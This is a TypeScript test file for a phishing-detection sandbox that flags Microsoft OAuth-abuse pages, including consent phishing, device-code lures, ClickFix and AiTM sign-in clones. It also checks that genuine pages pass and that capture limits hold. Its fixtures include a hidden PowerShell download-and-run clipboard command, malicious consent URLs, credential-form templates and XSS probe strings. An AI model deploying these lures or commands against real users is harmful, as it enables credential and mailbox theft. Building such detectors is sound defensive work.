/**
 * Phishing-intent and Microsoft OAuth-abuse page rules: one positive fixture per technique, the genuine pages that must
 * not be flagged high, a hostile assurance-text fixture, and the limits of the new extraction fields.
 */
import { describe, it } from 'node:test';
import assert from 'node:assert/strict';
import { CREDENTIAL_GROUP, analyzePage, combinedAssessment, identityFromScripts, techniqueOf } from '../shared/pageAnalysis';
import { CAPTURE_LIMITS, emptyPage, reduceLiveCapture, sanitizeCapture, type CaptureForm, type PageAction, type PageCapture, type PageContent, type ScriptSource } from '../shared/pageCapture';
import { OAUTH_GROUP } from '../shared/oauthMs';
import { assessUrl } from '../shared/url';
import type { UrlSignal } from '../shared/types';
import { EXTRACT_SCRIPT } from '../worker/_lib/pageExtract';
import { bqlData, extract } from './fixtures/sandbox';

const APP = '11111111-2222-3333-4444-555555555555';
const CLI = '04b07795-8ddb-461a-bbee-02f9e1bf7b46';
const AUTHZ = 'https://login.microsoftonline.com/common/oauth2/v2.0/authorize';

function cap(url: string, x: Partial<PageCapture> = {}, page: Partial<PageContent> = {}): PageCapture {
  const host = new URL(url).hostname;
  return {
    requestedUrl: url, finalUrl: url, finalHost: host, status: 200, documents: [{ url, status: 200 }], title: '', lang: 'en',
    meta: [], metaRefresh: null, canonical: null, headers: [], cookies: [], text: '', favicon: null, forms: [],
    page: { ...emptyPage(), ...page }, iframes: [], links: { total: 0, externalHosts: [] }, requests: [], hosts: [host], downloads: [], tls: null, truncated: [], ...x,
  };
}
const action = (text: string, target: string | null, kind: PageAction['kind'] = 'button'): PageAction => ({ kind, text, target, targetHost: target ? new URL(target).hostname : null, visible: true });
const pwForm = (x: Partial<CaptureForm> = {}): CaptureForm => ({
  actionUrl: 'https://portal.evil-docs.example/post', actionHost: 'portal.evil-docs.example', actionPath: '/post', method: 'post', crossSite: false, scriptedAction: false,
  inputs: [{ tag: 'input', type: 'email', name: 'loginfmt', autocomplete: null }, { tag: 'input', type: 'password', name: 'passwd', autocomplete: null }],
  hiddenNames: ['flowToken', 'canary'], hasPassword: true, hasCard: false, hasOtp: false, hasEmail: true, real: true, ...x,
});
const run = (c: PageCapture, scripts: ScriptSource[] = []) => analyzePage(c, scripts).signals;
const find = (s: UrlSignal[], id: string) => s.find((x) => x.id === id);
const high = (s: UrlSignal[]) => s.filter((x) => x.severity === 'high' || x.severity === 'critical');

describe('technique 1: OAuth consent phishing', () => {
  const consentUrl = `${AUTHZ}?client_id=${APP}&scope=offline_access%20Mail.Read%20Mail.Send%20Files.ReadWrite.All&redirect_uri=https%3A%2F%2Fcb.evil-docs.example%2Fauth&response_type=code`;

  it('a "Review document" button to an authorize URL with mail and file scopes on a DocuSign-styled page is high, with the evidence', () => {
    const c = cap('https://share.evil-docs.example/view', { title: 'DocuSign: Review document', text: 'You have a new document to review and sign. Sign in with Microsoft to open it.' }, { actions: [action('Review document', consentUrl)] });
    const s = run(c);
    const f = find(s, 'sandbox-oauth-consent')!;
    assert.equal(f.severity, 'high');
    assert.equal(f.group, OAUTH_GROUP);
    assert.equal(techniqueOf(f), 'OAuth consent phishing');
    const ev = f.evidence!.join(' | ');
    assert.match(ev, /client_id 11111111-2222-3333-4444-555555555555 \(not a known Microsoft app\)/);
    assert.match(ev, /scope offline_access Mail\.Read Mail\.Send Files\.ReadWrite\.All/);
    assert.match(ev, /redirect_uri host cb\.evil-docs\.example/);
    assert.match(ev, /brand named: “.*DocuSign/i);
  });

  it('the bare authorize URL (no lure) is medium with two risky scopes, and escalates with more scopes', () => {
    const two = `${AUTHZ}?client_id=${APP}&scope=Mail.Read%20Contacts.Read&redirect_uri=https%3A%2F%2Fapp.vendor.example%2Fcb`;
    assert.equal(find(run(cap(two)), 'sandbox-oauth-consent')?.severity, 'medium');
    assert.equal(find(run(cap(consentUrl)), 'sandbox-oauth-consent')?.severity, 'high');
  });

  it('a rendered consent screen with "unverified" and mail permissions is high', () => {
    const c = cap(`${AUTHZ}?client_id=${APP}&scope=Mail.Read`, { text: 'Permissions requested\nDoc Viewer Pro\nunverified\nThis app would like to:\nRead your mail\nMaintain access to data you have given it access to\nAccept' });
    assert.equal(find(run(c), 'sandbox-oauth-consent')?.severity, 'high');
  });
});

describe('technique 2: device code phishing', () => {
  it('a lure with a code, copy button and countdown on a non-Microsoft host is high', () => {
    const c = cap('https://teams-meeting.evil.example/join', { title: 'Microsoft Teams meeting', text: 'To join the meeting, verify your identity.\nGo to https://microsoft.com/devicelogin and enter this code: HXQ4M8BTP\nCode expires in 14:59' }, { actions: [action('Copy code', null)] });
    const f = find(run(c), 'sandbox-device-code')!;
    assert.equal(f.severity, 'high');
    assert.equal(f.group, OAUTH_GROUP);
    const ev = f.evidence!.join(' | ');
    assert.match(ev, /displayed code: HXQ4M8BTP/);
    assert.match(ev, /Copy/);
    assert.match(ev, /countdown/);
  });

  it('script that auto-opens the device-login tab counts as support', () => {
    const c = cap('https://doc.evil.example/', { text: 'Enter the code to access the file at microsoft.com/devicelogin' });
    const f = find(run(c, [{ inline: true, src: null, host: null, text: 'setTimeout(()=>window.open("https://microsoft.com/devicelogin"), 500)' }]), 'sandbox-device-code')!;
    assert.equal(f.severity, 'high');
  });

  it('Microsoft documentation explaining device login is low; the same lure on a SharePoint page is not discounted', () => {
    const text = 'To sign in, use a web browser to open the page https://microsoft.com/devicelogin and enter the code AB12CD34E to authenticate.';
    assert.equal(find(run(cap('https://learn.microsoft.com/en-us/entra/identity-platform/v2-oauth2-device-code', { text })), 'sandbox-device-code')?.severity, 'low');
    const lure = `${text} Enter this code to access the file. Code expires in 14:59`;
    assert.equal(find(run(cap('https://contoso.sharepoint.com/sites/x/doc.aspx', { text: lure })), 'sandbox-device-code')?.severity, 'high');
  });

  it("Microsoft's own device-login page is only an info note", () => {
    for (const u of ['https://microsoft.com/devicelogin', 'https://login.microsoftonline.com/common/oauth2/deviceauth']) {
      const s = run(cap(u, { text: 'Enter code. Enter the code displayed on your app or device.' }));
      assert.equal(find(s, 'sandbox-device-code-entry')?.severity, 'info', u);
      assert.deepEqual(high(s), [], u);
      assert.equal(techniqueOf(find(s, 'sandbox-device-code-entry')!), null);
    }
  });
});

describe('technique 3: OAuth redirection abuse', () => {
  it('a chain that starts on Microsoft sign-in with prompt=none and ends on another host is high', () => {
    const start = `${AUTHZ}?client_id=${APP}&response_type=code&scope=openid&prompt=none&redirect_uri=https%3A%2F%2Fland.evil.example%2Fp&state=dmljdGltQGNvbnRvc28uY29t`;
    const land = 'https://land.evil.example/p?error=interaction_required&state=dmljdGltQGNvbnRvc28uY29t';
    const c = cap(start, { finalUrl: land, finalHost: 'land.evil.example', documents: [{ url: start, status: 302 }, { url: land, status: 200 }] });
    const f = find(run(c), 'sandbox-oauth-redirect-abuse')!;
    assert.equal(f.severity, 'high');
    assert.equal(f.group, OAUTH_GROUP);
    assert.match(f.title, /land\.evil\.example/);
    const ev = f.evidence!.join(' | ');
    assert.match(ev, /prompt=none/);
    assert.match(ev, /state carries e-mail victim@contoso\.com/);
    assert.match(ev, /left Microsoft at land\.evil\.example/);
  });
});

describe('technique 4: first-party app abuse', () => {
  it('ConsentFix: Azure CLI link with a localhost redirect and "copy the entire URL" + a URL input is high', () => {
    const link = `${AUTHZ}?client_id=${CLI}&response_type=code&scope=https%3A%2F%2Fgraph.microsoft.com%2F.default%20offline_access&redirect_uri=http%3A%2F%2Flocalhost%3A8400`;
    const c = cap('https://verify.evil.example/', {
      text: 'Step 1: click Sign in. Step 2: when the page fails to load, copy the entire URL from the address bar. Step 3: paste the link below.',
      forms: [{ ...pwForm(), hasPassword: false, hasEmail: false, hiddenNames: [], inputs: [{ tag: 'input', type: 'text', name: 'u', autocomplete: null, placeholder: 'Paste the URL here' }] }],
    }, { actions: [action('Sign in', link)] });
    const f = find(run(c), 'sandbox-consentfix')!;
    assert.equal(f.severity, 'high');
    assert.equal(f.group, OAUTH_GROUP);
    assert.match(f.title, /Microsoft Azure CLI/);
    assert.match(f.evidence!.join(' | '), /localhost/);
    assert.equal(techniqueOf(f), 'First-party app abuse (ConsentFix)');
  });

  it('CoPhish: a Copilot Studio agent whose Login leads to a consent for a custom app is medium, never high', () => {
    const consent = `${AUTHZ}?client_id=${APP}&scope=Mail.ReadWrite%20offline_access&redirect_uri=https%3A%2F%2Ftoken.evil.example%2Fcb`;
    const c = cap('https://copilotstudio.microsoft.com/environments/x/bots/y/webchat', { title: 'Agent' }, { actions: [action('Login', consent)] });
    const s = run(c);
    assert.equal(find(s, 'sandbox-cophish')?.severity, 'medium');
    assert.equal(find(s, 'sandbox-cophish')?.group, OAUTH_GROUP);
  });

  it('ClickFix: Win+R / Ctrl+V steps after a script copies to the clipboard is high', () => {
    const c = cap('https://check.evil.example/', { text: 'Verify you are human. 1. Press Windows + R 2. Press CTRL + V 3. Press Enter' }, { actions: [action("I'm not a robot", null)] });
    const s = run(c, [{ inline: true, src: null, host: null, text: 'navigator.clipboard.writeText("powershell -w h -c iwr x|iex")' }]);
    const f = find(s, 'sandbox-clickfix')!;
    assert.equal(f.severity, 'high');
    assert.equal(techniqueOf(f), 'Fake CAPTCHA / ClickFix (paste and run)');
  });
});

describe('technique 5: cloned Microsoft sign-in (AiTM)', () => {
  it('kit fingerprints, Microsoft CDN, ESTSAUTH cookie and a password field on a non-Microsoft host are high, counted with the credential group', () => {
    const c = cap('https://login.evil-docs.example/common/login', {
      title: 'Sign in to your account', text: 'Microsoft\nSign in\nCan’t access your account?', forms: [pwForm()],
      hosts: ['login.evil-docs.example', 'aadcdn.msftauth.net'], cookies: [{ name: 'ESTSAUTH', secure: true, httpOnly: true, sameSite: null }],
    }, { kit: ['i0116', 'idSIButton9'] });
    const s = run(c);
    const f = find(s, 'sandbox-ms-aitm-clone')!;
    assert.equal(f.severity, 'high');
    assert.equal(f.group, CREDENTIAL_GROUP);
    const ev = f.evidence!.join(' | ');
    for (const e of ['element i0116', 'loads from aadcdn.msftauth.net', 'sets cookie ESTSAUTH', 'field loginfmt']) assert.ok(ev.includes(e), e);
    // One credential page is not counted several times: the credential group scores once.
    const grouped = s.filter((x) => x.group === CREDENTIAL_GROUP);
    assert.ok(grouped.length >= 2, grouped.map((x) => x.id).join());
    const lookup = { signals: [] as UrlSignal[], checked: 3, attempted: 4 };
    assert.equal(combinedAssessment(lookup, grouped, c).score, combinedAssessment(lookup, [grouped[0]], c).score);
  });
});

describe('technique 6: general phishing intent from what the page shows', () => {
  it('document lure next to a credential form is medium; fake update with a download is high; QR-only page is medium', () => {
    const doc = run(cap('https://docs.evil.example/', { text: 'A document has been shared with you. Sign in to view the document.', forms: [pwForm({ inputs: [{ tag: 'input', type: 'password', name: 'p', autocomplete: null }], hiddenNames: [] })] }));
    assert.equal(find(doc, 'sandbox-doc-lure')?.severity, 'medium');
    const upd = run(cap('https://upd.evil.example/', { text: 'Your browser is out of date. Update your browser to continue.', downloads: [{ url: 'https://upd.evil.example/u.exe', host: 'upd.evil.example', fileName: 'u.exe', contentType: 'application/octet-stream', bytes: 1 }] }));
    assert.equal(find(upd, 'sandbox-fake-update')?.severity, 'high');
    const qr = run(cap('https://qr.evil.example/', { text: 'Scan the QR code with your phone to re-authenticate.' }, { images: [{ alt: 'QR code', title: '', file: 'qr.png', host: 'qr.evil.example', width: 300, height: 300, dataUri: false }] }));
    assert.equal(find(qr, 'sandbox-qr-only')?.severity, 'medium');
    const prize = run(cap('https://win.evil.example/', { text: 'Congratulations! You have been selected. Claim your prize now.' }));
    assert.equal(find(prize, 'sandbox-prize-lure')?.severity, 'low');
  });

  it('a brand named only in a logo image on a page with a password form is still brand impersonation', () => {
    const c = cap('https://secure.evil-bank.example/', { text: 'Sign in', forms: [pwForm({ inputs: [{ tag: 'input', type: 'password', name: 'p', autocomplete: null }], hiddenNames: [] })] }, { images: [{ alt: 'PayPal', title: '', file: 'logo.svg', host: null, width: 120, height: 40, dataUri: false }] });
    assert.equal(find(run(c), 'sandbox-brand-paypal')?.severity, 'high');
  });
});

describe('genuine pages are not flagged high', () => {
  it("Microsoft's real sign-in page (kit fingerprints on Microsoft's host)", () => {
    const c = cap(`${AUTHZ}?client_id=${APP}&scope=openid%20profile%20User.Read&redirect_uri=https%3A%2F%2Fapp.customer.example%2Fcb`, {
      title: 'Sign in to your account', text: 'Microsoft\nSign in\nCan’t access your account?', forms: [{ ...pwForm(), actionUrl: 'https://login.microsoftonline.com/common/login', actionHost: 'login.microsoftonline.com', actionPath: '/common/login' }],
      hosts: ['login.microsoftonline.com', 'aadcdn.msftauth.net'], cookies: [{ name: 'ESTSAUTH', secure: true, httpOnly: true, sameSite: null }],
    }, { kit: ['i0116', 'idSIButton9', 'passwd'] });
    assert.deepEqual(high(run(c)).map((x) => x.id), []);
  });

  it('a real consent screen for a first-party app with ordinary scopes', () => {
    const c = cap(`${AUTHZ}?client_id=${CLI}&scope=openid%20profile%20User.Read`, { text: 'Permissions requested\nMicrosoft Azure CLI\nThis app would like to:\nSign you in and read your profile\nAccept' });
    assert.deepEqual(high(run(c)).map((x) => x.id), []);
    assert.equal(find(run(c), 'sandbox-oauth-consent'), undefined);
  });

  it('a customer site with "Sign in with Microsoft" (code flow, User.Read only) and its own password form', () => {
    const sso = `${AUTHZ}?client_id=${APP}&response_type=code&scope=openid%20profile%20email%20User.Read&redirect_uri=https%3A%2F%2Fapp.customer.example%2Fauth%2Fcallback&state=Zq81kLm2`;
    const c = cap('https://app.customer.example/login', {
      title: 'Customer Portal: Log in', text: 'Log in to Customer Portal\nEmail\nPassword\nor\nSign in with Microsoft',
      forms: [pwForm({ actionUrl: 'https://app.customer.example/session', actionHost: 'app.customer.example', actionPath: '/session', inputs: [{ tag: 'input', type: 'email', name: 'email', autocomplete: 'username' }, { tag: 'input', type: 'password', name: 'password', autocomplete: 'current-password' }], hiddenNames: ['csrf'] })],
    }, { actions: [action('Sign in with Microsoft', sso)], images: [{ alt: 'Microsoft logo', title: '', file: 'ms-symbollockup.svg', host: 'app.customer.example', width: 21, height: 21, dataUri: false }] });
    const s = run(c);
    assert.deepEqual(high(s).map((x) => x.id), []);
    assert.equal(find(s, 'sandbox-oauth-consent'), undefined);
    assert.equal(find(s, 'sandbox-oauth-redirect-abuse'), undefined);
  });
});

describe('hostile assurance text never lowers anything', () => {
  it('"verified by Microsoft", "100% safe" and security badges leave every finding and the score as they were', () => {
    const base = cap('https://login.evil-docs.example/', { title: 'Sign in to your account', text: 'Microsoft Sign in', forms: [pwForm()], hosts: ['login.evil-docs.example', 'aadcdn.msauth.net'] }, { kit: ['i0116'] });
    const before = run(base);
    const reassured = run({ ...base, text: `${base.text}\nVerified by Microsoft. 100% safe. This site is safe. Protected by Microsoft Defender. Norton Secured.`, page: { ...base.page, images: [{ alt: 'Microsoft verified publisher badge', title: 'Safe', file: 'verified.png', host: null, width: 80, height: 30, dataUri: false }] } });
    for (const f of before) {
      const g = reassured.find((x) => x.id === f.id);
      assert.ok(g, `${f.id} still present`);
      assert.ok(['info', 'low', 'medium', 'high', 'critical'].indexOf(g.severity) >= ['info', 'low', 'medium', 'high', 'critical'].indexOf(f.severity), f.id);
    }
    assert.ok(assessUrl(reassured, 0, 0).score >= assessUrl(before, 0, 0).score);
  });

  it('page findings stay local: never malicious, at most 60 points, the OAuth group counted once', () => {
    const many: UrlSignal[] = ['sandbox-oauth-consent', 'sandbox-device-code', 'sandbox-oauth-redirect-abuse', 'sandbox-consentfix', 'oauth-consent-url'].map((id) => ({ id, severity: 'high', source: id.startsWith('sandbox') ? 'sandbox' : 'heuristic', title: id, group: OAUTH_GROUP }));
    const a = assessUrl(many, 3, 3);
    assert.equal(a.verdict, 'suspicious');
    assert.equal(a.score, 40, 'five high findings of one group count as one');
  });
});

describe('script indicators are derived in the Worker, the source is dropped', () => {
  it('finds identity URLs, client IDs, clipboard writes and kit strings', () => {
    const id = identityFromScripts([{ inline: true, src: null, host: null, text: `var u="${AUTHZ}?client_id=${APP}&scope=Mail.Read"; var c={clientId:"${CLI}"}; document.execCommand('copy'); location.replace("https://login.microsoftonline.com/common/oauth2/deviceauth"); var f="flowToken";` }]);
    assert.equal(id.urls.length, 2);
    assert.ok(id.clientIds.includes(CLI));
    assert.equal(id.clipboardWrite, true);
    assert.equal(id.navigatesToIdentity, true);
    assert.deepEqual(id.kitStrings, ['flowToken']);
  });
});

describe('new extraction fields: sanitiser limits, validation and privacy', () => {
  it('headings, actions, labels and images are capped, listed under "capture truncated", and URLs re-validated', async () => {
    const ex = extract({
      text: 'x', forms: [{ action: '/p', method: 'post', inputs: [{ type: 'text', name: 'u', placeholder: 'Paste the URL', label: 'Link' } as never] }],
    });
    const raw = JSON.parse(ex);
    raw.page = {
      headings: Array.from({ length: 300 }, (_, i) => `H${i} ${'y'.repeat(500)}`),
      actions: [
        { k: 'link', t: 'Open', h: 'javascript:alert(1)' }, { k: 'button', t: 'Go', oc: "window.location='https://next.evil.example/a?x=1'" }, { k: 'data', t: 'D', d: '//cdn.evil.example/z' },
        ...Array.from({ length: 400 }, (_, i) => ({ k: 'link', t: `L${i}`, h: `https://l${i}.example.org/` })),
      ],
      labels: Array.from({ length: 200 }, () => 'label'),
      images: [{ alt: '<img src=x onerror=alert(1)>', src: 'data:image/png;base64,AAAA' }, { alt: 'Logo', src: 'https://img.example.org/a/microsoft_logo.png?v=1', w: 120, h: 40 }, ...Array.from({ length: 100 }, () => ({ alt: 'i', src: '/i.png' }))],
      noscript: 'n'.repeat(10_000), kit: ['i0116', '"><script>', 'x'.repeat(100)],
    };
    const { capture: c } = await sanitizeCapture('https://phish.example.net/login', bqlData({ extract: JSON.stringify(raw) }).data);
    assert.equal(c.page.headings.length, CAPTURE_LIMITS.headings);
    assert.ok(c.page.headings.every((h) => h.length <= CAPTURE_LIMITS.headingChars));
    assert.equal(c.page.actions.length, CAPTURE_LIMITS.actions);
    assert.equal(c.page.actions[0].target, null, 'javascript: is never a target');
    assert.equal(c.page.actions[1].target, 'https://next.evil.example/a?x=1', 'onclick navigation read for its target');
    assert.equal(c.page.actions[1].kind, 'onclick');
    assert.equal(c.page.actions[2].target, 'https://cdn.evil.example/z');
    assert.ok(!JSON.stringify(c).includes('window.location'), 'the onclick text itself is dropped');
    assert.equal(c.page.labels.length, CAPTURE_LIMITS.labels);
    assert.equal(c.page.images.length, CAPTURE_LIMITS.images);
    assert.deepEqual([c.page.images[0].dataUri, c.page.images[0].host, c.page.images[0].file], [true, null, null]);
    assert.deepEqual([c.page.images[1].host, c.page.images[1].file], ['img.example.org', 'microsoft_logo.png']);
    assert.equal(c.page.noscript.length, CAPTURE_LIMITS.noscriptChars);
    assert.deepEqual(c.page.kit, ['i0116']);
    assert.equal(c.forms[0].inputs[0].placeholder, 'Paste the URL');
    for (const what of ['headings', 'links and buttons', 'labels', 'images']) assert.ok(c.truncated.some((t) => t.startsWith(what)), what);
    assert.ok(!('value' in c.forms[0].inputs[0]));
  });

  it('the end-of-session reduction drops page text that could echo typed input', () => {
    const c = cap('https://x.example/', { text: 'typed@echo.example' }, { headings: ['Hello typed@echo.example'], labels: ['l'], actions: [action('a', 'https://x.example/?q=typed')], noscript: 'n' });
    const r = reduceLiveCapture(c);
    assert.deepEqual([r.text, r.page.headings, r.page.labels, r.page.actions, r.page.noscript], ['', [], [], [], '']);
  });

  it('the extraction script returns the page block from a page, never field values, and fetches nothing new', async () => {
    const fetched: string[] = [];
    const node = (tag: string, attrs: Record<string, string>, text = '', extra: Record<string, unknown> = {}) => ({
      tagName: tag.toUpperCase(), getAttribute: (n: string) => attrs[n] ?? null, hasAttribute: (n: string) => n in attrs, textContent: text, innerText: text,
      value: 'FIELD_VALUE_SECRET', getBoundingClientRect: () => ({ width: 100, height: 20, right: 100, bottom: 20 }), attributes: Object.entries(attrs).map(([name, value]) => ({ name, value })), ...extra,
    });
    const bySel: Record<string, unknown[]> = {
      'h1,h2,h3,[role="heading"]': [node('h1', {}, 'Verify your identity')],
      'a[href],button,input[type="submit"],input[type="button"],[role="button"],[onclick],[data-href],[data-url],[data-link]': [node('a', { href: 'https://microsoft.com/devicelogin' }, 'Open'), node('button', { onclick: "location.href='https://x.example/'" }, 'Copy code')],
      label: [node('label', {}, 'Paste link')],
      noscript: [node('noscript', {}, 'Enable JS')],
      'img,svg[aria-label],[role="img"]': [node('img', { alt: 'Microsoft', src: 'https://cdn.example.org/logo.png' })],
      'input,select,textarea': [node('input', { type: 'password', name: 'passwd' })],
    };
    const document = {
      baseURI: 'https://page.example.net/', title: 't', forms: [], scripts: [], documentElement: { getAttribute: () => null }, body: { innerText: 'hello' },
      querySelectorAll: (q: string) => bySel[q] ?? [], querySelector: (q: string) => (q === '[name="passwd"]' ? {} : null),
    };
    const AsyncFunction = Object.getPrototypeOf(async () => {}).constructor as new (...a: string[]) => (...v: unknown[]) => Promise<string>;
    const fn = new AsyncFunction('location', 'document', 'fetch', 'performance', 'getComputedStyle', EXTRACT_SCRIPT);
    const json = await fn({ href: 'https://page.example.net/' }, document, async (u: string) => { fetched.push(u); return new Response(''); }, { getEntriesByType: () => [] }, () => ({ visibility: 'visible', display: 'block', opacity: '1' }));
    const out = JSON.parse(json);
    assert.deepEqual(out.page.headings, ['Verify your identity']);
    assert.equal(out.page.actions[0].h, 'https://microsoft.com/devicelogin');
    assert.equal(out.page.actions[1].oc, "location.href='https://x.example/'");
    assert.deepEqual(out.page.labels, ['Paste link']);
    assert.equal(out.page.images[0].src, 'https://cdn.example.org/logo.png');
    assert.deepEqual(out.page.kit, ['passwd']);
    assert.equal(out.orphanInputs[0].name, 'passwd');
    assert.ok(!json.includes('FIELD_VALUE_SECRET'), 'never a field value');
    assert.deepEqual(fetched, [], 'images are read as text, never fetched');
    assert.equal('domSha256' in out, false, 'no rendered-DOM hash');
  });
});
